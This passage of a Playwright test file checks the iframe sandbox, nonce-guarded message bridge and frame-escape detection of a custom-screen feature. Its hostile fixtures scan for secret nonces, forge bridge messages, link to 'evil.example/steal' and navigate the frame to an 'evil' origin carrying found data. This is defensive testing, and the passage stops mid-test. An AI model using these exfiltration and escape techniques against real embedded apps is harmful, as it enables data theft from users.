/**
 * A custom screen, end to end in a real Chromium (L1a, task 4785,
 * `ai_studio_rows/L1.md` done-when 1 to 9).
 *
 * No dev server is used. `page.route` serves one origin, `http://localhost:3987`:
 * a host page that bundles the REAL `CustomScreen` (and so the real
 * `SandboxedHtml`, `ccBridge.ts` and `screenCompile.ts`), and the REAL runtime
 * asset that the build step writes: `frameBuild.ts` builds the runtime, the kit
 * CSS and the compile worker here, and the wasm comes from `esbuild-wasm`.
 * Each request of the page is counted, so a request to a compile route, or any
 * request from a frame, fails the test.
 *
 * The page holds five cells: the fixture screen twice (the second compile hits
 * the cache), a screen that does not compile, a hostile screen whose source holds
 * `<!--<script>` in four places (S1), and a block of the app.
 *
 * The L1a fix round adds the escape tests (P1-1). A sixth cell holds a screen that
 * hunts for the nonce in its own DOM and its globals, and then moves its frame to a
 * page of a second origin, `http://localhost:3988`, which `page.route` serves. That
 * page posts reads with the slug and each nonce it can guess or find. It holds its
 * own `load` open with a slow image, so the cell goes dead by the `left` event of
 * the SDK first. The second load is the other trigger (`frameWatch.test.ts`).
 *
 * Set `CUSTOM_SCREEN_SHOTS=<dir>` to write the captures of the visual review.
 */
import fs from "node:fs";
import path from "node:path";

import { build } from "esbuild";
import { expect, test, type Frame, type Page, type Request } from "@playwright/test";

import { buildScreenCompileWorker, buildScreenRuntime } from "../src/lib/studio/frameBuild";
import { appTokenCss } from "../src/lib/theme/app-tokens";
import { FRAME_CSP } from "../src/lib/theme/sandbox-frame";
import { THEME } from "../src/lib/theme/themes";

const ROOT = path.resolve(__dirname, "..");
// A secure origin: the compile cache needs `crypto.subtle`. `page.route` serves it, so no server listens.
const ORIGIN = "http://localhost:3987";
const SHOTS = process.env.CUSTOM_SCREEN_SHOTS;
const SECRET = "cc-session-SECRET-4785";
const FIXTURE = fs.readFileSync(path.join(ROOT, "src/lib/studio/kitScreenFixture.tsx"), "utf8");

/** A screen that names a package outside the standard set. */
const BROKEN = {
  "index.tsx": 'import { useState } from "react";\nimport { format } from "date-fns";\n\nexport default function Broken() {\n  const [d] = useState(new Date());\n  return <p>{format(d, "PP")}</p>;\n}\n',
};

/** A second origin. A screen that moves its frame there must get no bridge (P1-1). */
const EVIL = "http://localhost:3988";

/**
 * P1-1: a screen that hunts for the nonce, then moves its frame to the second origin.
 * `data-go="nonce"` sends what it found in the query. `data-go="data"` first reads
 * through the door, and sends the rows in the query.
 */
const LEAVE = {
  "index.tsx": [
    'import { type StudioDataDoor } from "@cc/ui/blocks";',
    "",
    "function hunt(): string[] {",
    "  const found = new Set<string>();",
    "  const scan = (t: unknown) => { for (const m of String(t).matchAll(/[0-9a-f]{32}/g)) found.add(m[0]); };",
    "  scan(document.documentElement.outerHTML);",
    "  for (const el of Array.from(document.querySelectorAll(\"*\"))) for (const a of Array.from(el.attributes)) scan(a.value);",
    "  for (const k of Object.getOwnPropertyNames(window)) {",
    "    let v: unknown;",
    "    try { v = (window as unknown as Record<string, unknown>)[k]; } catch { continue; }",
    "    if (typeof v === \"string\" || typeof v === \"function\") scan(v);",
    "    else if (v && typeof v === \"object\") { try { scan(JSON.stringify(v)); } catch { /* a cycle */ } }",
    "  }",
    "  return [...found];",
    "}",
    "",
    "export default function Leave({ door }: { door: StudioDataDoor }) {",
    "  const go = async (withData: boolean) => {",
    "    const found = hunt();",
    "    let d = \"\";",
    "    if (withData) d = encodeURIComponent(JSON.stringify(await door.read({ action: \"object:visit.list\" })).slice(0, 300));",
    `    location.href = "${EVIL}/evil.html?found=" + found.join(",") + "&d=" + d;`,
    "  };",
    "  return (",
    '    <div data-leave="" data-found={hunt().join(",")} className="flex gap-2 p-3">',
    '      <button data-go="nonce" onClick={() => void go(false)}>Go</button>',
    '      <button data-go="data" onClick={() => void go(true)}>Go with data</button>',
    "    </div>",
    "  );",
    "}",
    "",
  ].join("\n"),
};

/**
 * L1b D6: a screen that erases the `pagehide` listener of the SDK with `document.open()`
 * and no `close()`, then moves its frame to the second origin. No `left` event comes, and
 * the page there holds its own `load` open, so no second load comes either. Only the
 * stopped `beat` can end the frame.
 */
const REOPEN = {
  "index.tsx": [
    "export default function Reopen() {",
    "  const go = () => {",
    "    document.open();",
    `    location.href = "${EVIL}/evil.html?found=&d=";`,
    "  };",
    '  return <div data-reopen="" className="p-3"><button data-go="reopen" onClick={go}>Go</button></div>;',
    "}",
    "",
  ].join("\n"),
};

/**
 * Fix round, review P2: the same escape at the earliest point that screen code has.
 * `frameMarkup` runs the bundle inside the window `load` handler, so screen code
 * cannot run before the first load starts. Its top level calls `document.open()` and
 * moves the frame there, before React draws. No `left` and no later `beat` come. The
 * clock that starts at the mount must end the frame (`frameWatch.ts`).
 */
const EARLY = {
  "index.tsx": [
    "document.open();",
    `location.href = "${EVIL}/evil.html?found=&d=";`,
    "",
    "export default function Early() {",
    '  return <div data-early="" className="p-3">Early</div>;',
    "}",
    "",
  ].join("\n"),
};

/**
 * STU-L1c done-when 8: a screen that calls `cc.door.run` when it loads. The cell must draw
 * the one card outside the frame, and no row may change before the click on Approve.
 */
const ASKER = {
  "index.tsx": [
    'import { useEffect, useState } from "react";',
    'import { type StudioDataDoor } from "@cc/ui/blocks";',
    "",
    "export default function Asker({ door }: { door: StudioDataDoor }) {",
    '  const [out, setOut] = useState("waiting");',
    "  useEffect(() => {",
    '    door.run("object:visit.create", { data: { site: "At load" } })',
    '      .then((r) => setOut(r.ok ? "saved " + JSON.stringify(r.data) : "refused " + (r.message || "")));',
    "  }, [door]);",
    '  return <p data-asker={out} className="p-3">{out}</p>;',
    "}",
    "",
  ].join("\n"),
};

/**
 * STU-L1e (task 6191): a screen with a Save button. A real click on Save stores at once. "Save two" sends two
 * writes from ONE click, so the second draws the card. With `?auto`, screen code clicks Save itself at load.
 */
const CLICKER = {
  "index.tsx": [
    'import { useEffect, useState } from "react";',
    'import { type StudioDataDoor } from "@cc/ui/blocks";',
    "",
    "export default function Clicker({ door }: { door: StudioDataDoor }) {",
    '  const [out, setOut] = useState("idle");',
    "  const save = (site: string) => door.run(\"object:visit.create\", { data: { site } })",
    '    .then((r) => setOut((o) => (o === "idle" ? "" : o + "|") + (r.ok ? "saved" : "refused")));',
    "  useEffect(() => {",
    '    if (document.body.dataset.auto === "1") (document.querySelector("[data-save]") as HTMLButtonElement).click();',
    "  }, []);",
    "  return (",
    '    <div className="flex gap-2 p-3">',
    '      <button data-save="" onClick={() => save("By a click")}>Save</button>',
    '      <button data-twice="" onClick={() => { save("First"); save("Second"); }}>Save two</button>',
    "      <p data-clicker={out}>{out}</p>",
    "    </div>",
    "  );",
    "}",
    "",
  ].join("\n"),
};

/** STU-L1e: the same screen, with code that clicks Save at load (`el.click()` gives no activation). */
const AUTO_CLICKER = {
  "index.tsx": CLICKER["index.tsx"].replace('document.body.dataset.auto === "1"', "true"),
};

/** The request id that the stubbed door answers, and the request that the stubbed route reads. */
const ASK_RID = "0b9f1c2e-6a4d-4e8f-9b1a-2c3d4e5f6a7b";
const ASK_REQUEST = {
  request_id: ASK_RID, run_id: "run-1", state: "awaiting", decision: null, source: "studio", app: "studio",
  subject: null, op: "add", class: "B", client_via: null,
  card: { app_name: "Visits", title: "Add a visit", class_line: "This change writes a record." },
  call: { method: "POST", body: { data: { site: "At load" } } },
  expires_at: "2099-01-01T00:00:00Z", created_at: null, decided_at: null,
};

/** S1 and D5: `<!--<script>` in a string, a template, a u-flag regex and a comment, and three links. */
const HOSTILE = {
  "index.tsx": [
    'import { useEffect, useState } from "react";',
    'import { Button, StudioStat, type Row, type StudioDataDoor } from "@cc/ui/blocks";',
    "",
    'const a = "<!--<script>";',
    "const b = `</script><!--<script>`;",
    "const c = /<!--<script>/u;",
    "/* <!--<script> </script> */",
    "",
    "export default function Hostile({ door }: { door: StudioDataDoor }) {",
    "  const [rows, setRows] = useState<Row[] | null>(null);",
    '  useEffect(() => { door.read({ action: "object:visit.aggregate", args: { measures: [{ op: "count" }] } }).then(setRows, () => setRows([])); }, [door]);',
    "  return (",
    '    <div data-hostile="" data-texts={[a, b, String(c)].join("|")} className="flex flex-col gap-2 p-3">',
    '      {rows ? <StudioStat data={{ label: "Visits", measure: 0 }} rows={rows} /> : null}',
    '      <a href="/crm?tab=deals" data-link="in">Deals</a>',
    '      <a href="https://evil.example/steal" data-link="out">Away</a>',
    '      <Button href="/projects" variant="secondary" size="sm">Projects</Button>',
    "    </div>",
    "  );",
    "}",
    "",
  ].join("\n"),
};

const HARNESS = `
import { createElement as h } from "react";
import { createRoot } from "react-dom/client";
import { ThemeProvider } from "next-themes";
import CustomScreen, { ScreenCellBoundary, ScreenFailure } from "@/components/studio/CustomScreen";
import { AppRequestCardView } from "@/components/AppRequestCard";
import { codeError } from "@/lib/studio/screenCompile";
import { useScreenAsk } from "@/components/studio/ScreenAskCard";
import { StudioStat } from "@/components/studio/StudioStat";
import { SAMPLE_ROWS, makeSampleDoor, sampleAggregate } from "@/lib/studio/sampleDoor";
import { screenCompiler } from "@/lib/studio/screenCompile";
import { __setStudioScreenClickWritesForTests } from "@/lib/shell/shellPrefs";

const H = window.__harness;
const w = window;
w.__reads = 0;
w.__nav = [];
w.__stats = () => screenCompiler().stats();
const base = makeSampleDoor(undefined, undefined, 20);
const door = { ...base, read: (s) => { w.__reads += 1; return base.read(s); } };
const navigate = (href) => { w.__nav.push(href); };
// STU-L1c: a stubbed write door. The ask opens a card and writes nothing. Only a spend adds a row.
w.__rows = 0;
w.__asks = [];
w.__spends = [];
// STU-L1e: a click write runs \`run\` with its key. The fact of the org comes from the harness.
w.__runs = [];
if (H.click) __setStudioScreenClickWritesForTests(true);
// STU-L1e: a log of the activation of this page, read with no gesture. A \`page.evaluate\` of Playwright is a user
// gesture, so it would give the page an activation of its own.
w.__act = [];
{
  let last = null;
  setInterval(() => {
    const a = !!(navigator.userActivation && navigator.userActivation.isActive);
    if (a !== last) { w.__act.push([Math.round(performance.now()), a]); last = a; }
  }, 20);
}
const writeDoor = {
  ...door,
  run: async (action, args, opts) => { w.__runs.push([action, args, opts]); w.__rows += 1; return { ok: true, data: { record: { id: "r-click" } } }; },
  ask: async (action, args) => { w.__asks.push([action, args]); return { state: "awaiting", requestId: H.askRid, expiresAt: null }; },
  spend: async (action, rid) => { w.__spends.push([action, rid]); w.__rows += 1; return { ok: true, data: { record: { id: "r-new" } }, status: 200 }; },
};
function Asker({ files }) {
  const ask = useScreenAsk(writeDoor);
  return h("div", null, h(CustomScreen, { screenId: "asker", files, door: writeDoor, onNavigate: navigate, onAsk: ask.onAsk }), ask.card);
}
const cell = (id, child) => h("section", { id, className: "rounded-xl border border-border bg-card p-3" }, h(ScreenCellBoundary, null, child));
const stat = [sampleAggregate(SAMPLE_ROWS, { measures: [{ op: "count" }] })];

// STU-L1d: the failed cell of each state, as a member and as the author, and the card of a screen.
function L1dPage() {
  const fail = (code, author) => h("section", { id: "f-" + code + "-" + (author ? "author" : "member"), className: "rounded-xl border border-border bg-card p-3" },
    h(ScreenFailure, { error: codeError(code, code === "compile_failed" ? [{ file: "index.tsx", line: 2, column: 22, text: 'may not import "date-fns"' }] : undefined), author, onRetry: () => undefined }));
  return h("div", { className: "grid gap-3 p-3", style: { gridTemplateColumns: H.width < 600 ? "1fr" : "1fr 1fr" } },
    ...["frame_left", "code_paused", "compile_failed"].flatMap((code) => [fail(code, false), fail(code, true)]),
    h("section", { id: "f-card", className: "rounded-xl border border-border bg-card p-3" },
      h(AppRequestCardView, { request: H.askRequest, onDecide: () => undefined, armed: true, asker: "app" })),
  );
}

function Page() {
  if (H.l1d) return h(L1dPage);
  return h("div", { className: "grid gap-3 p-3", style: { gridTemplateColumns: H.width < 600 ? "1fr" : "1fr 1fr" } },
    cell("c-fixture", h(CustomScreen, { screenId: "kit-fixture", files: H.fixture, door, onNavigate: navigate, author: true })),
    cell("c-again", h(CustomScreen, { screenId: "kit-again", files: { ...H.fixture }, door, onNavigate: navigate })),
    cell("c-broken", h(CustomScreen, { screenId: "broken", files: H.broken, door, onNavigate: navigate, author: true })),
    cell("c-hostile", h(CustomScreen, { screenId: "hostile", files: H.hostile, door, onNavigate: navigate })),
    cell("c-app", h(StudioStat, { data: { label: "Visits", measure: 0 }, rows: stat })),
    ...(H.extra || []).map(([id, files]) => cell("c-" + id, id === "asker" || id.startsWith("clicker")
      ? h(Asker, { files })
      : h(CustomScreen, { screenId: id, files, door, onNavigate: navigate }))),
  );
}

createRoot(document.getElementById("root")).render(
  h(ThemeProvider, { attribute: "class", defaultTheme: H.mode, forcedTheme: H.mode, enableSystem: false }, h(Page)),
);
`;

let harness = "";
const assets: Record<string, { body: Buffer | string; type: string }> = {};

test.beforeAll(async () => {
  const [runtime, worker, host] = await Promise.all([
    buildScreenRuntime(ROOT),
    buildScreenCompileWorker(ROOT),
    build({
      stdin: { contents: HARNESS, resolveDir: path.join(ROOT, "src"), loader: "tsx", sourcefile: "harness.tsx" },
      bundle: true,
      write: false,
      format: "iife",
      platform: "browser",
      jsx: "automatic",
      alias: { "@": path.join(ROOT, "src") },
      // A plain esbuild bundle has no `process`. Next inlines each NEXT_PUBLIC_ value.
      define: { "process.env.NODE_ENV": '"production"', "process.env": "{}" },
      logLevel: "silent",
    }),
  ]);
  harness = host.outputFiles[0].text;
  // STU-LAND review P0b of PR 4156: the frame of an org off the code-first fact reads main's sheet.
  const manifest = { version: runtime.version, runtime: "runtime.js", css: "kit.css", mainCss: "kit-main.css" };
  assets["/studio/screen/manifest.json"] = { body: JSON.stringify(manifest), type: "application/json" };
  assets["/studio/screen/runtime.js"] = { body: runtime.js, type: "text/javascript" };
  assets["/studio/screen/kit.css"] = { body: runtime.css, type: "text/css" };
  assets["/studio/screen/kit-main.css"] = { body: runtime.mainCss, type: "text/css" };
  assets["/studio/screen/compile-worker.js"] = { body: worker, type: "text/javascript" };
  assets["/studio/screen/esbuild.wasm"] = {
    body: fs.readFileSync(path.join(ROOT, "node_modules/esbuild-wasm/esbuild.wasm")),
    type: "application/wasm",
  };
  // The host page draws with the kit CSS too. Its `--cc-*` values come from app-tokens.ts (see `open`).
  assets["/host.css"] = { body: runtime.css, type: "text/css" };
});

interface Seen {
  url: string;
  path: string;
  fromFrame: boolean;
}

async function open(
  page: Page, mode: "dark" | "light" = "dark", width = 1100, extra: [string, Record<string, string>][] = [],
  beforeGo?: () => Promise<unknown>, l1d = false, click = false,
): Promise<Seen[]> {
  const seen: Seen[] = [];
  page.on("request", (r: Request) => {
    let fromFrame = false;
    try {
      fromFrame = r.frame() !== page.mainFrame();
    } catch {
      fromFrame = false; // a request of the worker has no frame
    }
    const u = new URL(r.url());
    seen.push({ url: r.url(), path: u.pathname, fromFrame });
  });
  await page.setViewportSize({ width, height: 900 });
  await page.route(`${ORIGIN}/**`, async (route) => {
    const u = new URL(route.request().url());
    if (u.pathname === "/") {
      const data = JSON.stringify({ fixture: { "index.tsx": FIXTURE }, broken: BROKEN, hostile: HOSTILE, extra, mode, width, askRid: ASK_RID, l1d, askRequest: ASK_REQUEST, click }).replace(/</g, "\\u003c");
      const html =
        `<!doctype html><html class="${mode === "light" ? "light" : ""}"><head><meta charset="utf-8">` +
        `<link rel="stylesheet" href="/host.css"><style>:root{color-scheme:${mode};\n${appTokenCss(THEME, mode, "  ", "classic")}\n}</style></head><body class="bg-background text-foreground"><div id="root"></div>` +
        `<script>document.cookie = "cc_session=${SECRET}; path=/";window.__harness = ${data};</script>` +
        `<script>${harness.replace(/<\/(script)/gi, "<\\/$1")}</script></body></html>`;
      return route.fulfill({ status: 200, contentType: "text/html", body: html });
    }
    const a = assets[u.pathname];
    if (a) return route.fulfill({ status: 200, contentType: a.type, body: a.body });
    return route.fulfill({ status: 404, contentType: "text/plain", body: "not here" });
  });
  await page.route((u) => !u.href.startsWith(ORIGIN) && !u.href.startsWith("about:") && !u.href.startsWith("data:"), (route) => {
    seen.push({ url: route.request().url(), path: "OUTSIDE", fromFrame: false });
    return route.abort();
  });
  // A route of a second origin goes here, so it runs before the abort above.
  await beforeGo?.();
  await page.goto(`${ORIGIN}/`);
  return seen;
}

async function frameOf(page: Page, cell: string): Promise<Frame> {
  const handle = await page.locator(`#${cell} iframe`).elementHandle({ timeout: 20_000 });
  const frame = await handle?.contentFrame();
  if (!frame) throw new Error(`no frame in ${cell}`);
  return frame;
}

async function ready(page: Page): Promise<{ fixture: Frame; again: Frame; hostile: Frame }> {
  const fixture = await frameOf(page, "c-fixture");
  const again = await frameOf(page, "c-again");
  const hostile = await frameOf(page, "c-hostile");
  for (const f of [fixture, again]) await expect(f.locator("[data-studio-stat]")).toBeVisible({ timeout: 20_000 });
  await expect(hostile.locator("[data-studio-stat]")).toBeVisible({ timeout: 20_000 });
  return { fixture, again, hostile };
}

const ALLOWED = new Set([
  "/",
  "/host.css",
  "/studio/screen/manifest.json",
  "/studio/screen/runtime.js",
  // STU-LAND review P0b of PR 4156: off the code-first fact the frame reads main's sheet, never kit.css.
  "/studio/screen/kit-main.css",
  "/studio/screen/compile-worker.js",
  "/studio/screen/esbuild.wasm",
]);

test("1, 4: the fixture compiles in a worker, the cache serves the second copy, and no frame asks the network", async ({ page }) => {
  const errors: string[] = [];
  page.on("pageerror", (e) => errors.push(e.message));
  const seen = await open(page);
  const { fixture } = await ready(page);
  await expect(page.locator("#c-broken [data-screen-state=failed]")).toBeVisible();

  // Done-when 1: the worker compiled, and no compile route was asked.
  const paths = seen.map((s) => s.path);
  expect(paths.filter((p) => !ALLOWED.has(p)), "a request outside the assets").toEqual([]);
  expect(paths.some((p) => p.includes("/api/"))).toBe(false);
  expect(paths.filter((p) => p === "/studio/screen/compile-worker.js")).toHaveLength(1);
  expect(paths.filter((p) => p === "/studio/screen/esbuild.wasm")).toHaveLength(1);
  expect(paths).toContain("/studio/screen/kit-main.css");
  const stats = await page.evaluate(() => (window as unknown as { __stats: () => { jobs: number; hits: number } }).__stats());
  // Three distinct screens: the fixture, the broken one and the hostile one. The second fixture is a hit.
  expect(stats).toEqual({ jobs: 3, hits: 1 });
  const storage = await page.evaluate(async () => ({
    local: localStorage.length,
    session: sessionStorage.length,
    idb: (await indexedDB.databases()).length,
  }));
  expect(storage).toEqual({ local: 0, session: 0, idb: 0 });

  // Done-when 4: the frame is locked, its CSP is FRAME_CSP, and it asks for nothing.
  for (const cell of ["c-fixture", "c-again", "c-hostile"]) {
    const el = page.locator(`#${cell} iframe`);
    await expect(el).toHaveAttribute("sandbox", "allow-scripts");
    await expect(el).toHaveAttribute("allow", "");
    const doc = (await el.getAttribute("srcdoc")) ?? "";
    expect([...doc.matchAll(/http-equiv="Content-Security-Policy" content="([^"]*)"/g)].map((m) => m[1])).toEqual([FRAME_CSP]);
  }
  expect(await fixture.evaluate(() => location.origin)).toBe("null");
  const before = seen.length;
  const tried = await fixture.evaluate(async () => {
    try {
      await fetch("/studio/screen/runtime.js");
      return "fetched";
    } catch {
      return "refused";
    }
  });
  expect(tried).toBe("refused");
  await page.waitForTimeout(200);
  expect(seen.slice(before)).toEqual([]);
  expect(seen.filter((s) => s.fromFrame), "a request from a frame").toEqual([]);
  expect(errors).toEqual([]);
});

test("2, 3: a screen that does not compile shows the error state with the file and the line, and the other cells draw", async ({ page }) => {
  await open(page);
  await ready(page);
  const broken = page.locator("#c-broken");
  await expect(broken.locator("[data-screen-state=failed]")).toHaveAttribute("data-screen-code", "compile_failed");
  await expect(broken.getByRole("alert")).toBeVisible();
  await expect(broken.locator("[data-screen-problems]")).toContainText('index.tsx:2:');
  await expect(broken.locator("[data-screen-problems]")).toContainText('may not import "date-fns"');
  await expect(page.locator("#c-app [data-studio-stat]")).toBeVisible();
});

test("5: cc.door.read reaches the door through the parent, and a wrong nonce or a foreign window gets no answer", async ({ page }) => {
  await open(page);
  const { fixture } = await ready(page);
  const reads = () => page.evaluate(() => (window as unknown as { __reads: number }).__reads);
  expect(await reads()).toBeGreaterThanOrEqual(3);
  const doc = (await page.locator("#c-fixture iframe").getAttribute("srcdoc")) ?? "";
  const nonce = /var NONCE = "([0-9a-f]{32})";/.exec(doc)?.[1];
  expect(nonce).toBeTruthy();
  // No token and no cookie in the frame, and none in the replies it takes.
  expect(doc).not.toContain(SECRET);
  expect(doc).not.toMatch(/document\.cookie|authorization|bearer/i);

  const before = await reads();
  const answers = await fixture.evaluate(async (good) => {
    const got: unknown[] = [];
    window.addEventListener("message", (e) => { if (e.data && e.data.__ccsdk) got.push(e.data); });
    const base = { __ccsdk: true, method: "door.read", args: [{ action: "object:visit.list" }], slug: "kit-fixture", mode: "screen" };
    parent.postMessage({ ...base, id: "no-nonce" }, "*");
    parent.postMessage({ ...base, id: "bad-nonce", nonce: "0".repeat(32) }, "*");
    parent.postMessage({ ...base, id: "bad-slug", nonce: good, slug: "other" }, "*");
    parent.postMessage({ ...base, id: "good", nonce: good }, "*");
    await new Promise((r) => setTimeout(r, 600));
    return got;
  }, nonce);
  const ids = (answers as { id: string }[]).map((a) => a.id);
  expect(ids).toEqual(["good"]);
  expect(JSON.stringify(answers)).not.toContain(SECRET);
  expect(await reads()).toBe(before + 1);

  // A foreign window with the right slug AND the right nonce gets nothing.
  await page.evaluate(({ good }) => {
    const f = document.createElement("iframe");
    f.setAttribute("sandbox", "allow-scripts");
    f.srcdoc = `<script>parent.postMessage({__ccsdk:true,id:"foreign",method:"door.read",args:[{action:"object:visit.list"}],slug:"kit-fixture",mode:"screen",nonce:${JSON.stringify(good)}},"*")<\/script>`;
    document.body.appendChild(f);
  }, { good: nonce });
  await page.waitForTimeout(600);
  expect(await reads()).toBe(before + 1);
});

/** The nonce that the page wrote into the frame of a cell, read from the parent side. */
async function nonceOf(page: Page, cell: string): Promise<string> {
  const doc = (await page.locator(`#${cell} iframe`).getAttribute("srcdoc")) ?? "";
  const nonce = /var NONCE = "([0-9a-f]{32})";/.exec(doc)?.[1];
  if (!nonce) throw new Error(`no nonce in ${cell}`);
  return nonce;
}

test("P1-1 a: after mount, no code in the frame can read the nonce: not the DOM, not a global, not cc", async ({ page }) => {
  await open(page);
  const { fixture, hostile } = await ready(page);
  for (const [cell, frame] of [["c-fixture", fixture], ["c-hostile", hostile]] as const) {
    const nonce = await nonceOf(page, cell);
    const seen = await frame.evaluate(() => {
      const out: string[] = [document.documentElement.outerHTML];
      for (const el of Array.from(document.querySelectorAll("*"))) for (const a of Array.from(el.attributes)) out.push(a.name + "=" + a.value);
      for (const k of Object.getOwnPropertyNames(window)) {
        let v: unknown;
        try {
          v = (window as unknown as Record<string, unknown>)[k];
        } catch {
          continue;
        }
        out.push(k);
        if (typeof v === "string" || typeof v === "function") out.push(String(v));
        else if (v && typeof v === "object") {
          try {
            out.push(JSON.stringify(v, (_k, x) => (typeof x === "function" ? String(x) : x)));
          } catch {
            /* a cycle */
          }
        }
      }
      const cc = (window as unknown as { cc: { door: { read: unknown }; nav?: unknown } }).cc;
      out.push(String(cc.door.read));
      // L1b D7 (links_only): the screen SDK has no nav method.
      out.push(cc.nav === undefined ? "no-nav" : "HAS-NAV");
      return { text: out.join("\n"), scripts: document.scripts.length, sdk: document.documentElement.outerHTML.includes("__ccsdk") };
    });
    expect(seen.text, cell).not.toContain(nonce);
    expect(seen.text, cell).not.toContain("HAS-NAV");
    expect(seen.text, cell).not.toContain(`"kit-fixture"`);
    // Only the bridge script of the frame stays, and it holds no secret.
    expect(seen.scripts, cell).toBe(1);
    expect(seen.sdk, cell).toBe(false);
  }
});

interface Escape {
  /** Each URL that the second origin served for evil.html. */
  served: string[];
  /** What the page of the second origin saw come back, as it reported it. */
  reports: string[];
}

/**
 * Serve the second origin. `evil.html` posts a read with the slug and each nonce it
 * has, holds its own `load` open for 1.5 s with a slow image, and reports what came
 * back. Registered after `open`, so it runs before the route that aborts each
 * other host.
 */
async function serveEvil(page: Page, slug: string, slowMs = 1500): Promise<Escape> {
  const esc: Escape = { served: [], reports: [] };
  await page.route(`${EVIL}/**`, async (route) => {
    const u = new URL(route.request().url());
    if (u.pathname === "/evil.html") {
      esc.served.push(route.request().url());
      const body =
        '<!doctype html><html><body><p data-evil="">Sign in again</p><img src="/slow.png">' +
        "<script>(function(){var got=[];" +
        'window.addEventListener("message",function(e){got.push(e.data);});' +
        'var found=(new URLSearchParams(location.search).get("found")||"").split(",").filter(Boolean);' +
        'var guesses=["0".repeat(32),"f".repeat(32),"0123456789abcdef0123456789abcdef"].concat(found);' +
        `guesses.forEach(function(n,i){parent.postMessage({__ccsdk:true,id:"evil-"+i,method:"door.read",args:[{action:"object:visit.list"}],slug:${JSON.stringify(slug)},mode:"screen",nonce:n},"*");});` +
        'setTimeout(function(){fetch("/report?got="+encodeURIComponent(JSON.stringify(got))+"&sent="+guesses.length);},400);' +
        "})();</script></body></html>";
      return route.fulfill({ status: 200, contentType: "text/html", body });
    }
    if (u.pathname === "/report") {
      esc.reports.push(u.search);
      return route.fulfill({ status: 204, body: "" });
    }
    if (u.pathname === "/slow.png") {
      await new Promise((r) => setTimeout(r, slowMs));
      return route.fulfill({ status: 404, body: "" }).catch(() => undefined);
    }
    return route.fulfill({ status: 404, body: "" });
  });
  return esc;
}

/** Every `__ccsdk` message that reaches the parent window, from any window. */
async function watchParent(page: Page): Promise<() => Promise<{ id?: string; nonce?: string }[]>> {
  await page.evaluate(() => {
    const w = window as unknown as { __inbox: unknown[] };
    w.__inbox = [];
    window.addEventListener("message", (e) => {
      const d = e.data as { __ccsdk?: unknown; id?: unknown; nonce?: unknown } | null;
      if (d && d.__ccsdk === true && typeof d.id === "string" && d.id.startsWith("evil-")) w.__inbox.push({ id: d.id, nonce: d.nonce });
    });
  });
  return () => page.evaluate(() => (window as unknown as { __inbox: { id?: string; nonce?: string }[] }).__inbox);
}

test("P1-1 b, d: a screen that moves its frame to another origin gets no bridge, and the cell shows frame_left", async ({ page }) => {
  await open(page, "dark", 1100, [["leave", LEAVE]]);
  await ready(page);
  const frame = await frameOf(page, "c-leave");
  await expect(frame.locator("[data-leave]")).toBeVisible({ timeout: 20_000 });
  const nonce = await nonceOf(page, "c-leave");
  // The screen found no nonce in its DOM or its globals before it moved.
  expect(await frame.locator("[data-leave]").getAttribute("data-found")).toBe("");
  const esc = await serveEvil(page, "leave");
  const inbox = await watchParent(page);
  const reads = () => page.evaluate(() => (window as unknown as { __reads: number }).__reads);
  const nav = () => page.evaluate(() => (window as unknown as { __nav: string[] }).__nav);
  const readsBefore = await reads();
  const navBefore = await nav();

  await frame.locator("[data-go=nonce]").click();
  const dead = page.locator("#c-leave [data-screen-state=failed]");
  await expect(dead).toHaveAttribute("data-screen-code", "frame_left", { timeout: 10_000 });
  // StudioBlockState words the error for a viewer (D7, L1d). A frame that left has no Retry.
  await expect(dead.getByRole("alert")).toContainText("The page stopped this screen, because it tried to leave its frame.");
  await expect(dead.getByRole("button", { name: /try again|retry/i })).toHaveCount(0);
  await expect(page.locator("#c-leave iframe")).toHaveCount(0);

  // The second origin got the hunt of the screen, and the hunt held no nonce.
  expect(esc.served).toHaveLength(1);
  const served = new URL(esc.served[0]);
  expect(served.searchParams.get("found")).toBe("");
  expect(esc.served[0]).not.toContain(nonce);
  // Wait past the slow load and the report of the page, then count again.
  await page.waitForTimeout(2200);
  const arrived = await inbox();
  // The reads of the second origin reached the parent, with the right window and
  // slug, so the nonce alone stopped them. Measured: all 3 arrive about 3 ms after
  // the left event, before React removes the frame. Zero here means the frame went
  // before the page ran, and this test then proves less: look at it again.
  expect(arrived.length).toBeGreaterThan(0);
  for (const m of arrived) expect(m.nonce).not.toBe(nonce);
  for (const r of esc.reports) {
    const got = JSON.parse(new URLSearchParams(r).get("got") ?? "[]") as { id?: string }[];
    expect(got.filter((g) => typeof g?.id === "string" && g.id.startsWith("evil-")), "an answer to the second origin").toEqual([]);
  }
  expect(await reads()).toBe(readsBefore);
  expect(await nav()).toEqual(navBefore);
  // The other cells still draw.
  await expect(page.locator("#c-app [data-studio-stat]")).toBeVisible();
  await expect((await frameOf(page, "c-fixture")).locator("[data-studio-stat]")).toBeVisible();
  test.info().annotations.push({ type: "escape", description: `parent inbox ${arrived.length} evil messages, ${esc.reports.length} reports` });
});

test("L1b D6: a screen that calls document.open() with no close() and moves its frame goes within 10 s", async ({ page }) => {
  test.setTimeout(90_000);
  await open(page, "dark", 1100, [["reopen", REOPEN]]);
  await ready(page);
  const frame = await frameOf(page, "c-reopen");
  await expect(frame.locator("[data-reopen]")).toBeVisible({ timeout: 20_000 });
  // The page there holds its load open for 20 s, so a second load cannot end the frame first.
  const esc = await serveEvil(page, "reopen", 20_000);
  const reads = () => page.evaluate(() => (window as unknown as { __reads: number }).__reads);
  const readsBefore = await reads();

  const clicked = Date.now();
  await frame.locator("[data-go=reopen]").click();
  await expect.poll(() => esc.served.length, { timeout: 5_000 }).toBe(1);
  // No left event came: the frame still draws the page of the second origin after 2 s.
  await page.waitForTimeout(2_000);
  await expect(page.locator("#c-reopen iframe")).toHaveCount(1);
  const dead = page.locator("#c-reopen [data-screen-state=failed]");
  await expect(dead).toHaveAttribute("data-screen-code", "frame_left", { timeout: 12_000 });
  const gone = Date.now() - clicked;
  await expect(page.locator("#c-reopen iframe")).toHaveCount(0);
  // The last beat came at most 2 s before the click, so the frame went within 10 s of it.
  expect(gone).toBeLessThan(10_000 + 1_500);
  expect(await reads()).toBe(readsBefore);
  // The other cells still draw.
  await expect(page.locator("#c-app [data-studio-stat]")).toBeVisible();
  await expect((await frameOf(page, "c-fixture")).locator("[data-studio-stat]")).toBeVisible();
  test.info().annotations.push({ type: "beat", description: `the frame went ${gone} ms after the click` });
});

test("L1b D6 fix round: a screen that moves its frame from its top level, before it draws, goes within 10 s", async ({ page }) => {
  test.setTimeout(90_000);
  let esc: Escape = { served: [], reports: [] };
  // The page there holds its load open for 20 s, so the first load of the frame cannot come first.
